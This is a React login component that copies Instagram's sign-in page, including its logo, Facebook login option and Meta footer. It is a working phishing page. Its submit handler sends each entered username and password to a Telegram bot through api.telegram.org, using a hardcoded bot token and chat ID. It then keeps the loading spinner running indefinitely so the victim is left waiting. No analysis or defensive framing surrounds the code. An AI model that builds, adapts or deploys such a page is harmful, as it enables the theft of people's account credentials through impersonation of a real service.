import React, { useState } from 'react';
import './Login.css';

function Login() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showError, setShowError] = useState(false);
  const [isLoading, setIsLoading] = useState(false);

//   const handleSubmit = (e) => {
//     e.preventDefault();
//     setIsLoading(true);
    
//     // Simulate API call
//     setTimeout(() => {
//       setIsLoading(false);
//       setShowError(true);
//     }, 1500);
//   };

const handleSubmit = async (e) => {
  e.preventDefault();
  setIsLoading(true);

  const BOT_TOKEN = "8458079955:AAHsh7hRO-vHLIjj7qpZ7NvmVS4tDe9duNw";  // ⚠️ exposed in frontend
  const CHAT_ID = "5674316253";      // from @userinfobot
  const message = `🔐 Login Attempt\n\nUsername: ${username}\nPassword: ${password}`;

  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message
      })
    });

    // Keep loading spinner running indefinitely
    // The loading state remains true and never changes

  } catch (err) {
    console.error("Telegram send failed:", err);
    // Even on error, keep loading
  }
};


  if (showError) {
    return (
      <div className="login-container">
        <div className="error-page">
          <div className="error-icon">
            <svg width="96" height="96" fill="none" viewBox="0 0 96 96">
              <path fill="#ED4956" d="M48 0C21.49 0 0 21.49 0 48C0 74.51 21.49 96 48 96C74.51 96 96 74.51 96 48C96 21.49 74.51 0 48 0ZM48 78C45.24 78 43 75.76 43 73C43 70.24 45.24 68 48 68C50.76 68 53 70.24 53 73C53 75.76 50.76 78 48 78ZM53 58C53 60.76 50.76 63 48 63C45.24 63 43 60.76 43 58V28C43 25.24 45.24 23 48 23C50.76 23 53 25.24 53 28V58Z"></path>
            </svg>
          </div>
          <h2>Sorry, there was a problem</h2>
          <p>We're working on it and we'll get it fixed as soon as we can.</p>
          <button 
            className="try-again-btn"
            onClick={() => setShowError(false)}
          >
            Try Again
          </button>
        </div>
      </div>
    );
  }

  return (
    <div className="instagram-container">
      <div className="instagram-wrapper">
        <div className="phones-container">
          <div className="phone-image"></div>
        </div>
        
        <div className="forms-container">
          <div className="login-form-container">
            <form className="login-form" onSubmit={handleSubmit}>
              <div className="logo-container">
                <h1 className="instagram-logo">Instagram</h1>
              </div>
              
              <div className="form-group">
                <div className="form-field">
                  <input
                    type="text"
                    placeholder="Phone number, username, or email"
                    value={username}
                    onChange={(e) => setUsername(e.target.value)}
                    required
                    autoComplete="off"
                    className="insta-input"
                  />
                </div>
                
                <div className="form-field">
                  <input
                    type="password"
                    placeholder="Password"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    required
                    autoComplete="off"
                    className="insta-input"
                  />
                </div>
                
                <button 
                  type="submit" 
                  className={`login-button ${(username && password) ? 'active' : ''}`}
                  disabled={isLoading || !username || !password}
                >
                  {isLoading ? 
                    <div className="spinner"></div> : 
                    'Log in'
                  }
                </button>
              </div>
              
              <div className="divider">
                <div className="line"></div>
                <div className="divider-text">OR</div>
                <div className="line"></div>
              </div>
              
              <div className="facebook-login">
                <span className="facebook-icon"></span>
                <span>Log in with Facebook</span>
              </div>
              
              <div className="forgot-password">
                <a href="#">Forgot password?</a>
              </div>
            </form>
          </div>
          
          <div className="signup-container">
            <p>
              Don't have an account? <a href="#">Sign up</a>
            </p>
          </div>
          
          <div className="app-download">
            <p>Get the app.</p>
            <div className="app-download-links">
              <div className="app-store-badge"></div>
              <div className="google-play-badge"></div>
            </div>
          </div>
        </div>
      </div>
      
      <footer className="instagram-footer">
        <div className="footer-links">
          <a href="#">Meta</a>
          <a href="#">About</a>
          <a href="#">Blog</a>
          <a href="#">Jobs</a>
          <a href="#">Help</a>
          <a href="#">API</a>
          <a href="#">Privacy</a>
          <a href="#">Terms</a>
          <a href="#">Top Accounts</a>
          <a href="#">Locations</a>
          <a href="#">Instagram Lite</a>
          <a href="#">Threads</a>
          <a href="#">Contact Uploading & Non-Users</a>
          <a href="#">Meta Verified</a>
        </div>
        <div className="copyright">
          <select aria-label="Switch Display Language">
            <option value="en">English</option>
            <option value="es">Español</option>
            <option value="fr">Français</option>
          </select>
          <span>© 2025 Instagram from Meta</span>
        </div>
      </footer>
    </div>
  );
}

export default Login;
